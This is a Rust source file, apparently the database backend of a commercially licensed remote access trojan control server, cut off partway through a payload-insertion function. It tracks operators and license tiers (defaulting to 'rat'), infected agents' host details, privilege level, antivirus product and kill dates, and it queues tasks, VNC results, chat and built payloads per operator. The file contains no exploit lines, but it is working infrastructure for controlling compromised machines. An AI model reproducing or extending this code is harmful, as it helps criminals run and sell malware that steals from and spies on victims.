use base64::Engine as _;
use sha2::{Digest, Sha256};
use sqlx::PgPool;

use crate::protocol::{CheckIn, Task, TaskResult};

// ============================================================================
// Operators
// ============================================================================

pub async fn create_operator(
    pool: &PgPool,
    username: &str,
    password_hash: &str,
    role: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO operators (username, password_hash, role) VALUES ($1, $2, $3)
         ON CONFLICT(username) DO NOTHING"
    )
        .bind(username)
        .bind(password_hash)
        .bind(role)
        .execute(pool)
        .await?;
    Ok(())
}

/// Try to create an operator. Returns Ok(true) on success, Ok(false) if the
/// username already exists (UNIQUE constraint violation).
pub async fn try_create_operator(
    pool: &PgPool,
    username: &str,
    password_hash: &str,
    role: &str,
) -> Result<bool, sqlx::Error> {
    let result = sqlx::query(
        "INSERT INTO operators (username, password_hash, role) VALUES ($1, $2, $3)",
    )
    .bind(username)
    .bind(password_hash)
    .bind(role)
    .execute(pool)
    .await;

    match result {
        Ok(_) => Ok(true),
        Err(sqlx::Error::Database(ref db_err)) if db_err.message().contains("duplicate key") => Ok(false),
        Err(e) => Err(e),
    }
}

pub async fn get_operator_password_hash(
    pool: &PgPool,
    username: &str,
) -> Result<Option<String>, sqlx::Error> {
    let row: Option<(String,)> =
        sqlx::query_as("SELECT password_hash FROM operators WHERE username = $1")
            .bind(username)
            .fetch_optional(pool)
            .await?;
    Ok(row.map(|r| r.0))
}

// ============================================================================
// License Keys
// ============================================================================

/// Activate a license key for a user. If the key already exists and was
/// activated by the same user, allow re-authentication. If activated by
/// a different user, reject. Checks revocation status and tracks use_count.
/// Returns true if the key was previously unregistered (not pre-inserted via admin).
pub async fn activate_license_key(
    pool: &PgPool,
    key_id: &str,
    created_at: i64,
    expires_at: i64,
    username: &str,
    activation_ip: &str,
) -> Result<bool, String> {
    // Check if key already exists
    let existing: Option<(Option<String>, i64)> =
        sqlx::query_as("SELECT activated_by, revoked FROM license_keys WHERE key_id = $1")
            .bind(key_id)
            .fetch_optional(pool)
            .await
            .map_err(|e| format!("database error: {}", e))?;

    match existing {
        Some((_, 1)) => {
            Err("license key has been revoked".into())
        }
        Some((Some(activated_by), _)) => {
            // Already activated — allow only if same user
            if activated_by == username {
                sqlx::query(
                    "UPDATE license_keys SET use_count = use_count + 1, activation_ip = $1 WHERE key_id = $2",
                )
                .bind(activation_ip)
                .bind(key_id)
                .execute(pool)
                .await
                .map_err(|e| format!("database error: {}", e))?;
                Ok(false)
            } else {
                Err("license key already redeemed".into())
            }
        }
        Some((None, _)) => {
            // Key exists but not activated (pre-inserted via admin panel)
            sqlx::query(
                "UPDATE license_keys SET activated_by = $1, activated_at = CURRENT_TIMESTAMP, use_count = use_count + 1, activation_ip = $2 WHERE key_id = $3",
            )
            .bind(username)
            .bind(activation_ip)
            .bind(key_id)
            .execute(pool)
            .await
            .map_err(|e| format!("database error: {}", e))?;
            Ok(false)
        }
        None => {
            // New key — not pre-registered (unregistered activation)
            sqlx::query(
                "INSERT INTO license_keys (key_id, created_at, expires_at, activated_by, activated_at, activation_ip, use_count)
                 VALUES ($1, $2, $3, $4, CURRENT_TIMESTAMP, $5, 1)",
            )
            .bind(key_id)
            .bind(created_at)
            .bind(expires_at)
            .bind(username)
            .bind(activation_ip)
            .execute(pool)
            .await
            .map_err(|e| format!("database error: {}", e))?;
            Ok(true)
        }
    }
}

/// Get the latest license expiry timestamp for a given operator.
pub async fn get_operator_license_expiry(
    pool: &PgPool,
    username: &str,
) -> Result<Option<i64>, sqlx::Error> {
    let row: Option<(i64,)> = sqlx::query_as(
        "SELECT MAX(expires_at) FROM license_keys WHERE activated_by = $1 AND revoked = 0",
    )
    .bind(username)
    .fetch_optional(pool)
    .await?;
    Ok(row.map(|r| r.0))
}

/// Get the role for an operator.
pub async fn get_operator_role(
    pool: &PgPool,
    username: &str,
) -> Result<Option<String>, sqlx::Error> {
    let row: Option<(String,)> =
        sqlx::query_as("SELECT role FROM operators WHERE username = $1")
            .bind(username)
            .fetch_optional(pool)
            .await?;
    Ok(row.map(|r| r.0))
}

/// Record type for admin operator listing.
#[derive(Debug, Clone, serde::Serialize)]
pub struct OperatorRecord {
    pub id: i64,
    pub username: String,
    pub role: String,
    pub created_at: String,
}

/// List all operators.
pub async fn get_all_operators(pool: &PgPool) -> Result<Vec<OperatorRecord>, sqlx::Error> {
    let rows: Vec<(i64, String, String, String)> =
        sqlx::query_as("SELECT id, username, role, created_at FROM operators ORDER BY id")
            .fetch_all(pool)
            .await?;
    Ok(rows
        .into_iter()
        .map(|r| OperatorRecord {
            id: r.0,
            username: r.1,
            role: r.2,
            created_at: r.3,
        })
        .collect())
}

/// Record type for admin license key listing.
#[derive(Debug, Clone, serde::Serialize)]
pub struct LicenseKeyRecord {
    pub key_id: String,
    pub created_at: i64,
    pub expires_at: i64,
    pub activated_by: Option<String>,
    pub activated_at: Option<String>,
    pub revoked: bool,
    pub revoked_at: Option<String>,
    pub revoked_by: Option<String>,
    pub activation_ip: Option<String>,
    pub use_count: i64,
    pub max_agents: i64,
    pub generated_by: String,
    pub status: String,
    pub tier: String,
}

/// List all license keys with computed status.
pub async fn get_all_license_keys(pool: &PgPool) -> Result<Vec<LicenseKeyRecord>, sqlx::Error> {
    let rows: Vec<(String, i64, i64, Option<String>, Option<String>, i64, Option<String>, Option<String>, Option<String>, i64, i64, String, String)> =
        sqlx::query_as(
            "SELECT key_id, created_at, expires_at, activated_by, activated_at,
                    revoked, revoked_at, revoked_by, activation_ip, use_count,
                    max_agents, generated_by, tier
             FROM license_keys ORDER BY created_at DESC",
        )
        .fetch_all(pool)
        .await?;

    let now = chrono::Utc::now().timestamp();
    Ok(rows
        .into_iter()
        .map(|r| {
            let revoked = r.5 != 0;
            let status = if revoked {
                "revoked".to_string()
            } else if r.2 <= now {
                "expired".to_string()
            } else if r.3.is_some() {
                "active".to_string()
            } else {
                "unused".to_string()
            };
            LicenseKeyRecord {
                key_id: r.0,
                created_at: r.1,
                expires_at: r.2,
                activated_by: r.3,
                activated_at: r.4,
                revoked,
                revoked_at: r.6,
                revoked_by: r.7,
                activation_ip: r.8,
                use_count: r.9,
                max_agents: r.10,
                generated_by: r.11,
                status,
                tier: r.12,
            }
        })
        .collect())
}

/// Revoke a license key. Returns false if key not found or already revoked.
pub async fn revoke_license_key(
    pool: &PgPool,
    key_id: &str,
    revoked_by: &str,
) -> Result<bool, sqlx::Error> {
    let result = sqlx::query(
        "UPDATE license_keys SET revoked = 1, revoked_at = CURRENT_TIMESTAMP, revoked_by = $1
         WHERE key_id = $2 AND revoked = 0",
    )
    .bind(revoked_by)
    .bind(key_id)
    .execute(pool)
    .await?;
    Ok(result.rows_affected() > 0)
}

/// Delete revoked keys older than the given age (in seconds).
pub async fn purge_revoked_keys(
    pool: &PgPool,
    max_age_secs: i64,
) -> Result<u64, sqlx::Error> {
    let result = sqlx::query(
        "DELETE FROM license_keys WHERE revoked = 1 AND revoked_at IS NOT NULL
         AND EXTRACT(EPOCH FROM (CURRENT_TIMESTAMP - revoked_at::timestamptz)) >= $1",
    )
    .bind(max_age_secs)
    .execute(pool)
    .await?;
    Ok(result.rows_affected())
}

/// Pre-insert a license key record at generation time (before activation).
pub async fn insert_license_key_record(
    pool: &PgPool,
    key_id: &str,
    created_at: i64,
    expires_at: i64,
    max_agents: i64,
    generated_by: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO license_keys (key_id, created_at, expires_at, max_agents, generated_by)
         VALUES ($1, $2, $3, $4, $5)",
    )
    .bind(key_id)
    .bind(created_at)
    .bind(expires_at)
    .bind(max_agents)
    .bind(generated_by)
    .execute(pool)
    .await?;
    Ok(())
}

/// Set the tier on a license key.
pub async fn set_license_key_tier(
    pool: &PgPool,
    key_id: &str,
    tier: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE license_keys SET tier = $2 WHERE key_id = $1")
        .bind(key_id)
        .bind(tier)
        .execute(pool)
        .await?;
    Ok(())
}

/// Get the tier from a license key.
pub async fn get_license_key_tier(
    pool: &PgPool,
    key_id: &str,
) -> Result<String, sqlx::Error> {
    let row: Option<(String,)> =
        sqlx::query_as("SELECT tier FROM license_keys WHERE key_id = $1")
            .bind(key_id)
            .fetch_optional(pool)
            .await?;
    Ok(row.map(|r| r.0).unwrap_or_else(|| "rat".to_string()))
}

/// Set the tier on an operator (called during license activation).
pub async fn set_operator_tier(
    pool: &PgPool,
    username: &str,
    tier: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE operators SET tier = $2 WHERE username = $1")
        .bind(username)
        .bind(tier)
        .execute(pool)
        .await?;
    Ok(())
}

/// Get the tier for an operator.
pub async fn get_operator_tier(
    pool: &PgPool,
    username: &str,
) -> Result<String, sqlx::Error> {
    let row: Option<(String,)> =
        sqlx::query_as("SELECT tier FROM operators WHERE username = $1")
            .bind(username)
            .fetch_optional(pool)
            .await?;
    Ok(row.map(|r| r.0).unwrap_or_else(|| "rat".to_string()))
}

/// Extend the license for an operator by adding seconds to their most recent active key.
/// If `new_expires_at` is provided, sets it directly. Otherwise adds `add_seconds` to current expiry.
pub async fn extend_operator_license(
    pool: &PgPool,
    username: &str,
    add_seconds: i64,
) -> Result<bool, sqlx::Error> {
    // Find the latest active (non-revoked) key for this operator
    let key: Option<(String, i64)> = sqlx::query_as(
        "SELECT key_id, expires_at FROM license_keys
         WHERE activated_by = $1 AND revoked = 0
         ORDER BY expires_at DESC LIMIT 1",
    )
    .bind(username)
    .fetch_optional(pool)
    .await?;

    match key {
        Some((key_id, current_expires)) => {
            let new_expires = if add_seconds >= 4294967295 {
                // Lifetime
                4294967295_i64
            } else {
                current_expires + add_seconds
            };
            sqlx::query("UPDATE license_keys SET expires_at = $1 WHERE key_id = $2")
                .bind(new_expires)
                .bind(&key_id)
                .execute(pool)
                .await?;
            Ok(true)
        }
        None => Ok(false),
    }
}

/// Update the tier on all active license keys for an operator, and on the operator record itself.
pub async fn set_operator_license_tier(
    pool: &PgPool,
    username: &str,
    tier: &str,
) -> Result<bool, sqlx::Error> {
    // Update operator record
    sqlx::query("UPDATE operators SET tier = $2 WHERE username = $1")
        .bind(username)
        .bind(tier)
        .execute(pool)
        .await?;

    // Update all active license keys for this operator
    let result = sqlx::query(
        "UPDATE license_keys SET tier = $2 WHERE activated_by = $1 AND revoked = 0",
    )
    .bind(username)
    .bind(tier)
    .execute(pool)
    .await?;

    Ok(result.rows_affected() > 0)
}

/// Check if a key_id already exists in the database.
pub async fn check_key_exists(pool: &PgPool, key_id: &str) -> Result<bool, sqlx::Error> {
    let row: Option<(i64,)> =
        sqlx::query_as("SELECT 1::bigint FROM license_keys WHERE key_id = $1")
            .bind(key_id)
            .fetch_optional(pool)
            .await?;
    Ok(row.is_some())
}

/// Insert an audit log entry.
pub async fn insert_license_audit(
    pool: &PgPool,
    event_type: &str,
    key_id: Option<&str>,
    username: Option<&str>,
    ip_address: Option<&str>,
    details: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO license_audit_log (event_type, key_id, username, ip_address, details)
         VALUES ($1, $2, $3, $4, $5)",
    )
    .bind(event_type)
    .bind(key_id)
    .bind(username)
    .bind(ip_address)
    .bind(details)
    .execute(pool)
    .await?;
    Ok(())
}

// ============================================================================
// Chat (uses tasks + task_results filtered by command='chat')
// ============================================================================

#[derive(Debug, Clone, serde::Serialize)]
pub struct ChatMessage {
    pub id: String,
    pub direction: String, // "operator" or "agent"
    pub sender: String,
    pub message: String,
    pub timestamp: String,
}

/// Get chat history for an agent by querying tasks with command='chat'
/// and their corresponding results.
pub async fn get_chat_messages(
    pool: &PgPool,
    agent_id: &str,
) -> Result<Vec<ChatMessage>, sqlx::Error> {
    // Fetch all chat tasks
    let tasks: Vec<(String, String, String, String)> = sqlx::query_as(
        "SELECT task_id, args, operator, created_at
         FROM tasks WHERE agent_id = $1 AND command = 'chat'
         ORDER BY created_at ASC",
    )
    .bind(agent_id)
    .fetch_all(pool)
    .await?;

    let mut messages = Vec::new();

    for (task_id, args_json, operator, created_at) in &tasks {
        // Parse the operator's message from args
        let args: Vec<String> = serde_json::from_str(args_json).unwrap_or_default();
        let msg_text = args.first().cloned().unwrap_or_default();

        messages.push(ChatMessage {
            id: format!("{}-op", task_id),
            direction: "operator".to_string(),
            sender: operator.clone(),
            message: msg_text,
            timestamp: created_at.clone(),
        });

        // Check for a response (task result)
        let result: Option<(String, String)> = sqlx::query_as(
            "SELECT output, received_at FROM task_results
             WHERE task_id = $1 AND agent_id = $2 LIMIT 1",
        )
        .bind(task_id)
        .bind(agent_id)
        .fetch_optional(pool)
        .await?;

        if let Some((output, received_at)) = result {
            if !output.is_empty() {
                messages.push(ChatMessage {
                    id: format!("{}-agent", task_id),
                    direction: "agent".to_string(),
                    sender: "agent".to_string(),
                    message: output,
                    timestamp: received_at,
                });
            }
        }
    }

    Ok(messages)
}

// ============================================================================
// Agents
// ============================================================================

pub async fn upsert_agent(
    pool: &PgPool,
    checkin: &CheckIn,
    listener_id: &str,
    external_ip: &str,
    owner: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO agents (
            agent_id, hostname, username, domain, internal_ip, pid, ppid,
            os_version, arch, process_name, elevated, integrity_level,
            sleep_interval, jitter_percent, kill_date, status, listener_id, external_ip, owner, av_product
        ) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, $13, $14, $15, 'alive', $16, $17, $18, $19)
        ON CONFLICT(agent_id) DO UPDATE SET
            hostname = excluded.hostname,
            username = excluded.username,
            domain = excluded.domain,
            internal_ip = excluded.internal_ip,
            pid = excluded.pid,
            ppid = excluded.ppid,
            os_version = excluded.os_version,
            arch = excluded.arch,
            process_name = excluded.process_name,
            elevated = excluded.elevated,
            integrity_level = excluded.integrity_level,
            sleep_interval = excluded.sleep_interval,
            jitter_percent = excluded.jitter_percent,
            kill_date = excluded.kill_date,
            av_product = excluded.av_product,
            status = 'alive',
            last_seen = CURRENT_TIMESTAMP",
    )
    .bind(&checkin.agent_id)
    .bind(&checkin.hostname)
    .bind(&checkin.username)
    .bind(&checkin.domain)
    .bind(&checkin.internal_ip)
    .bind(checkin.pid as i64)
    .bind(checkin.ppid as i64)
    .bind(&checkin.os_version)
    .bind(&checkin.arch)
    .bind(&checkin.process_name)
    .bind(checkin.elevated as i64)
    .bind(checkin.integrity_level as i64)
    .bind(checkin.sleep_interval as i64)
    .bind(checkin.jitter_percent as i64)
    .bind(checkin.kill_date)
    .bind(listener_id)
    .bind(external_ip)
    .bind(owner)
    .bind(&checkin.av_product)
    .execute(pool)
    .await?;
    Ok(())
}

pub async fn update_agent_status(
    pool: &PgPool,
    agent_id: &str,
    status: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE agents SET status = $1 WHERE agent_id = $2")
        .bind(status)
        .bind(agent_id)
        .execute(pool)
        .await?;
    Ok(())
}

/// Delete an agent and all associated data (session keys, tags, tasks, results).
pub async fn delete_agent(
    pool: &PgPool,
    agent_id: &str,
) -> Result<bool, sqlx::Error> {
    let mut tx = pool.begin().await?;

    // Delete dependent records first
    sqlx::query("DELETE FROM agent_tags WHERE agent_id = $1")
        .bind(agent_id)
        .execute(&mut *tx)
        .await?;
    sqlx::query("DELETE FROM task_results WHERE agent_id = $1")
        .bind(agent_id)
        .execute(&mut *tx)
        .await?;
    sqlx::query("DELETE FROM tasks WHERE agent_id = $1")
        .bind(agent_id)
        .execute(&mut *tx)
        .await?;
    sqlx::query("DELETE FROM session_keys WHERE agent_id = $1")
        .bind(agent_id)
        .execute(&mut *tx)
        .await?;

    let result = sqlx::query("DELETE FROM agents WHERE agent_id = $1")
        .bind(agent_id)
        .execute(&mut *tx)
        .await?;

    tx.commit().await?;
    Ok(result.rows_affected() > 0)
}

/// Ban an agent (reject future check-ins).
pub async fn ban_agent(pool: &PgPool, agent_id: &str) -> Result<bool, sqlx::Error> {
    let result = sqlx::query("UPDATE agents SET banned = 1 WHERE agent_id = $1")
        .bind(agent_id)
        .execute(pool)
        .await?;
    Ok(result.rows_affected() > 0)
}

/// Unban an agent (allow check-ins again).
pub async fn unban_agent(pool: &PgPool, agent_id: &str) -> Result<bool, sqlx::Error> {
    let result = sqlx::query("UPDATE agents SET banned = 0 WHERE agent_id = $1")
        .bind(agent_id)
        .execute(pool)
        .await?;
    Ok(result.rows_affected() > 0)
}

/// Check if an agent is banned.
pub async fn is_agent_banned(pool: &PgPool, agent_id: &str) -> Result<bool, sqlx::Error> {
    let row: Option<(i64,)> =
        sqlx::query_as("SELECT banned FROM agents WHERE agent_id = $1")
            .bind(agent_id)
            .fetch_optional(pool)
            .await?;
    Ok(row.map(|r| r.0 != 0).unwrap_or(false))
}

pub async fn update_agent_last_seen(
    pool: &PgPool,
    agent_id: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE agents SET last_seen = CURRENT_TIMESTAMP, status = 'alive' WHERE agent_id = $1")
        .bind(agent_id)
        .execute(pool)
        .await?;
    Ok(())
}

/// Fetch all agents from the database (used on startup to repopulate memory).
/// Returns (CheckIn, listener_id, external_ip, owner) tuples.
pub async fn get_all_agents(
    pool: &PgPool,
) -> Result<Vec<(crate::protocol::CheckIn, String, String, String, String, String)>, sqlx::Error> {
    // sqlx tuple FromRow supports up to 16 columns, so we split into two queries.
    // First: core agent fields (15 columns).
    let rows: Vec<(String, String, String, String, String, i64, i64, String, String, String, i64, i64, i64, i64, i64)> = sqlx::query_as(
        "SELECT agent_id, hostname, username, domain, internal_ip, pid, ppid,
                os_version, arch, process_name, elevated, integrity_level,
                sleep_interval, jitter_percent, kill_date
         FROM agents",
    )
    .fetch_all(pool)
    .await?;

    let mut result = Vec::with_capacity(rows.len());
    for r in rows {
        let agent_id = r.0.clone();
        let mut checkin = crate::protocol::CheckIn {
            agent_id: r.0,
            hostname: r.1,
            username: r.2,
            domain: r.3,
            internal_ip: r.4,
            pid: r.5 as u32,
            ppid: r.6 as u32,
            os_version: r.7,
            arch: r.8,
            process_name: r.9,
            elevated: r.10 != 0,
            integrity_level: r.11 as u32,
            sleep_interval: r.12 as u32,
            jitter_percent: r.13 as u32,
            kill_date: r.14,
            av_product: String::new(),
        };
        // Fetch metadata + timestamps separately to stay within tuple size limits.
        let meta: Option<(String, String, String, String, String, String)> =
            sqlx::query_as("SELECT listener_id, external_ip, owner, first_seen::text, last_seen::text, av_product FROM agents WHERE agent_id = $1")
                .bind(&agent_id)
                .fetch_optional(pool)
                .await?;
        let (listener_id, external_ip, owner, first_seen, last_seen, av_product) = meta.unwrap_or_default();
        checkin.av_product = av_product;
        result.push((checkin, listener_id, external_ip, owner, first_seen, last_seen));
    }

    Ok(result)
}

/// Look up which operator built the payload that matches a given agent pubkey hash.
/// Computes SHA256 of each payload's `agent_pubkey` and compares with the provided hash.
// PERF: O(n) scan over all payloads — should be optimized with a pre-computed
// index (e.g. a `pubkey_hash` column populated at build time) if the payloads
// table grows large.
pub async fn lookup_payload_owner_by_pubkey_hash(
    pool: &PgPool,
    pubkey_hash: &[u8],
) -> Option<String> {
    let rows: Vec<(String, String)> = sqlx::query_as(
        "SELECT agent_pubkey, built_by FROM payloads",
    )
    .fetch_all(pool)
    .await
    .ok()?;

    for (agent_pubkey_hex, built_by) in rows {
        if let Some(pubkey_bytes) = hex_decode(&agent_pubkey_hex) {
            let hash = Sha256::digest(&pubkey_bytes);
            if hash.as_slice() == pubkey_hash {
                return Some(built_by);
            }
        }
    }

    None
}

/// Decode a hex string to bytes. Returns None on invalid input.
fn hex_decode(s: &str) -> Option<Vec<u8>> {
    if s.len() % 2 != 0 {
        return None;
    }
    (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&s[i..i + 2], 16).ok())
        .collect()
}

/// Fetch all session keys from the database (used on startup to repopulate memory).
pub async fn get_all_session_keys(
    pool: &PgPool,
) -> Result<Vec<(String, Vec<u8>)>, sqlx::Error> {
    let rows: Vec<(String, Vec<u8>)> =
        sqlx::query_as("SELECT agent_id, session_key FROM session_keys")
            .fetch_all(pool)
            .await?;
    Ok(rows)
}

// ============================================================================
// Session Keys
// ============================================================================

pub async fn store_session_key(
    pool: &PgPool,
    agent_id: &str,
    session_key: &[u8; 32],
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO session_keys (agent_id, session_key) VALUES ($1, $2)
         ON CONFLICT(agent_id) DO UPDATE SET session_key = excluded.session_key, created_at = CURRENT_TIMESTAMP",
    )
    .bind(agent_id)
    .bind(session_key.as_slice())
    .execute(pool)
    .await?;
    Ok(())
}

// ============================================================================
// Tasks
// ============================================================================

pub async fn insert_task(
    pool: &PgPool,
    agent_id: &str,
    task: &Task,
    operator: &str,
) -> Result<(), sqlx::Error> {
    let args_json = serde_json::to_string(&task.args).unwrap_or_else(|_| "[]".to_string());
    sqlx::query(
        "INSERT INTO tasks (task_id, agent_id, command, args, data, timeout, operator)
         VALUES ($1, $2, $3, $4, $5, $6, $7)",
    )
    .bind(&task.task_id)
    .bind(agent_id)
    .bind(&task.command)
    .bind(&args_json)
    .bind(task.data.as_slice())
    .bind(task.timeout as i64)
    .bind(operator)
    .execute(pool)
    .await?;
    Ok(())
}

pub async fn update_task_status(
    pool: &PgPool,
    task_id: &str,
    status: &str,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE tasks SET status = $1 WHERE task_id = $2")
        .bind(status)
        .bind(task_id)
        .execute(pool)
        .await?;
    Ok(())
}

/// Fetch all tasks for an agent (for API history).
pub async fn get_tasks_for_agent(
    pool: &PgPool,
    agent_id: &str,
) -> Result<Vec<crate::tasks::TaskRecord>, sqlx::Error> {
    let rows: Vec<(String, String, String, String, i64, String, String, String)> = sqlx::query_as(
        "SELECT task_id, agent_id, command, args, timeout, status, created_at, operator
         FROM tasks WHERE agent_id = $1 ORDER BY created_at DESC LIMIT 1000",
    )
    .bind(agent_id)
    .fetch_all(pool)
    .await?;

    Ok(rows
        .into_iter()
        .map(|r| {
            let args: Vec<String> = serde_json::from_str(&r.3).unwrap_or_default();
            crate::tasks::TaskRecord {
                task_id: r.0,
                agent_id: r.1,
                command: r.2,
                args,
                timeout: r.4 as u32,
                status: r.5,
                created_at: r.6,
                operator: r.7,
            }
        })
        .collect())
}

// ============================================================================
// Task Results
// ============================================================================

pub async fn insert_task_result(
    pool: &PgPool,
    agent_id: &str,
    result: &TaskResult,
) -> Result<(), sqlx::Error> {
    tracing::info!(
        task_id = %result.task_id,
        agent_id = %agent_id,
        data_len = result.data.len(),
        "DB: inserting task result with {} bytes of data",
        result.data.len()
    );
    // Ensure the task exists before inserting its result. The agent may
    // report results for internally-generated task IDs (e.g. VNC start/stop)
    // that were never stored in the tasks table. Create a placeholder row
    // so the FOREIGN KEY constraint is satisfied.
    sqlx::query(
        "INSERT INTO tasks (task_id, agent_id, command, status)
         VALUES ($1, $2, 'agent_internal', 'completed')
         ON CONFLICT DO NOTHING",
    )
    .bind(&result.task_id)
    .bind(agent_id)
    .execute(pool)
    .await?;

    sqlx::query(
        "INSERT INTO task_results (task_id, agent_id, success, output, data, error_code, error_message)
         VALUES ($1, $2, $3, $4, $5, $6, $7)",
    )
    .bind(&result.task_id)
    .bind(agent_id)
    .bind(result.success as i64)
    .bind(&result.output)
    .bind(result.data.as_slice())
    .bind(result.error_code as i64)
    .bind(&result.error_message)
    .execute(pool)
    .await?;

    // Also update the task status
    let status = if result.success { "completed" } else { "failed" };
    update_task_status(pool, &result.task_id, status).await?;

    Ok(())
}

pub async fn get_results_for_agent(
    pool: &PgPool,
    agent_id: &str,
) -> Result<Vec<crate::tasks::TaskResultRecord>, sqlx::Error> {
    let rows: Vec<(String, String, i64, String, Vec<u8>, i64, String, String)> = sqlx::query_as(
        "SELECT task_id, agent_id, success, output, data, error_code, error_message, received_at
         FROM task_results WHERE agent_id = $1 ORDER BY received_at DESC LIMIT 1000",
    )
    .bind(agent_id)
    .fetch_all(pool)
    .await?;

    tracing::info!(
        agent_id = %agent_id,
        count = rows.len(),
        "DB: fetched {} results for agent",
        rows.len()
    );

    Ok(rows
        .into_iter()
        .map(|r| {
            let blob_len = r.4.len();
            let data = if r.4.is_empty() {
                None
            } else {
                Some(base64::engine::general_purpose::STANDARD.encode(&r.4))
            };
            tracing::debug!(
                task_id = %r.0,
                blob_bytes = blob_len,
                has_data = data.is_some(),
                "DB: result blob={} bytes, b64={}",
                blob_len,
                data.as_ref().map(|d| d.len()).unwrap_or(0)
            );
            crate::tasks::TaskResultRecord {
                task_id: r.0,
                agent_id: r.1,
                success: r.2 != 0,
                output: r.3,
                data,
                error_code: r.5 as i32,
                error_message: r.6,
                received_at: r.7,
            }
        })
        .collect())
}

// ============================================================================
// Events
// ============================================================================

pub async fn insert_event(
    pool: &PgPool,
    event: &crate::events::Event,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO events (event_id, event_type, agent_id, operator, message, timestamp, severity)
         VALUES ($1, $2, $3, $4, $5, $6, $7)",
    )
    .bind(&event.event_id)
    .bind(&event.event_type)
    .bind(&event.agent_id)
    .bind(&event.operator)
    .bind(&event.message)
    .bind(event.timestamp)
    .bind(&event.severity)
    .execute(pool)
    .await?;
    Ok(())
}

pub async fn get_recent_events(
    pool: &PgPool,
    limit: i64,
) -> Result<Vec<crate::events::Event>, sqlx::Error> {
    let rows: Vec<(String, String, String, String, String, i64, String)> = sqlx::query_as(
        "SELECT event_id, event_type, agent_id, operator, message, timestamp, severity
         FROM events ORDER BY timestamp DESC LIMIT $1",
    )
    .bind(limit)
    .fetch_all(pool)
    .await?;

    Ok(rows
        .into_iter()
        .map(|r| crate::events::Event {
            event_id: r.0,
            event_type: r.1,
            agent_id: r.2,
            operator: r.3,
            message: r.4,
            timestamp: r.5,
            severity: r.6,
        })
        .collect())
}

// ============================================================================
// Agent Tags
// ============================================================================

pub async fn get_agent_tags(
    pool: &PgPool,
    agent_id: &str,
) -> Result<Vec<String>, sqlx::Error> {
    let rows: Vec<(String,)> =
        sqlx::query_as("SELECT tag FROM agent_tags WHERE agent_id = $1 ORDER BY tag")
            .bind(agent_id)
            .fetch_all(pool)
            .await?;
    Ok(rows.into_iter().map(|r| r.0).collect())
}

pub async fn set_agent_tags(
    pool: &PgPool,
    agent_id: &str,
    tags: &[String],
) -> Result<(), sqlx::Error> {
    let mut tx = pool.begin().await?;

    sqlx::query("DELETE FROM agent_tags WHERE agent_id = $1")
        .bind(agent_id)
        .execute(&mut *tx)
        .await?;

    for tag in tags {
        sqlx::query("INSERT INTO agent_tags (agent_id, tag) VALUES ($1, $2) ON CONFLICT DO NOTHING")
            .bind(agent_id)
            .bind(tag)
            .execute(&mut *tx)
            .await?;
    }

    tx.commit().await?;
    Ok(())
}

pub async fn get_all_agent_tags(
    pool: &PgPool,
) -> Result<std::collections::HashMap<String, Vec<String>>, sqlx::Error> {
    let rows: Vec<(String, String)> =
        sqlx::query_as("SELECT agent_id, tag FROM agent_tags ORDER BY agent_id, tag")
            .fetch_all(pool)
            .await?;

    let mut map: std::collections::HashMap<String, Vec<String>> = std::collections::HashMap::new();
    for (agent_id, tag) in rows {
        map.entry(agent_id).or_default().push(tag);
    }
    Ok(map)
}

// ============================================================================
// Listeners
// ============================================================================

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct ListenerRecord {
    pub listener_id: String,
    pub name: String,
    pub protocol: String,
    pub bind_address: String,
    pub bind_port: u32,
    pub active: bool,
    pub tls_cert_path: String,
    pub tls_key_path: String,
    pub created_at: String,
}

pub async fn insert_listener(
    pool: &PgPool,
    listener: &ListenerRecord,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO listeners (listener_id, name, protocol, bind_address, bind_port, active, tls_cert_path, tls_key_path)
         VALUES ($1, $2, $3, $4, $5, $6, $7, $8)",
    )
    .bind(&listener.listener_id)
    .bind(&listener.name)
    .bind(&listener.protocol)
    .bind(&listener.bind_address)
    .bind(listener.bind_port as i64)
    .bind(listener.active as i64)
    .bind(&listener.tls_cert_path)
    .bind(&listener.tls_key_path)
    .execute(pool)
    .await?;
    Ok(())
}

pub async fn get_listeners(pool: &PgPool) -> Result<Vec<ListenerRecord>, sqlx::Error> {
    let rows: Vec<(String, String, String, String, i64, i64, String, String, String)> =
        sqlx::query_as(
            "SELECT listener_id, name, protocol, bind_address, bind_port, active, tls_cert_path, tls_key_path, created_at
             FROM listeners ORDER BY created_at DESC",
        )
        .fetch_all(pool)
        .await?;

    Ok(rows
        .into_iter()
        .map(|r| ListenerRecord {
            listener_id: r.0,
            name: r.1,
            protocol: r.2,
            bind_address: r.3,
            bind_port: r.4 as u32,
            active: r.5 != 0,
            tls_cert_path: r.6,
            tls_key_path: r.7,
            created_at: r.8,
        })
        .collect())
}

pub async fn update_listener_active(
    pool: &PgPool,
    listener_id: &str,
    active: bool,
) -> Result<(), sqlx::Error> {
    sqlx::query("UPDATE listeners SET active = $1 WHERE listener_id = $2")
        .bind(active as i64)
        .bind(listener_id)
        .execute(pool)
        .await?;
    Ok(())
}

// ============================================================================
// Payloads
// ============================================================================

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct PayloadRecord {
    pub payload_id: String,
    pub name: String,
    pub config_json: String,
    pub file_path: String,
    pub file_size: i64,
    pub agent_pubkey: String,
    pub built_by: String,
    pub built_at: String,
    pub status: String,
}

pub async fn insert_payload(
    pool: &PgPool,
    payload: &PayloadRecord,
) -> Result<(), sqlx::Error> {
    sqlx::query(
        "INSERT INTO payloads (payload_id, name, config_json, file_path, file_size, agent_pubkey, built_by, built_at, status)
         VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9)",
    )
    .bind(&payload.payload_id)
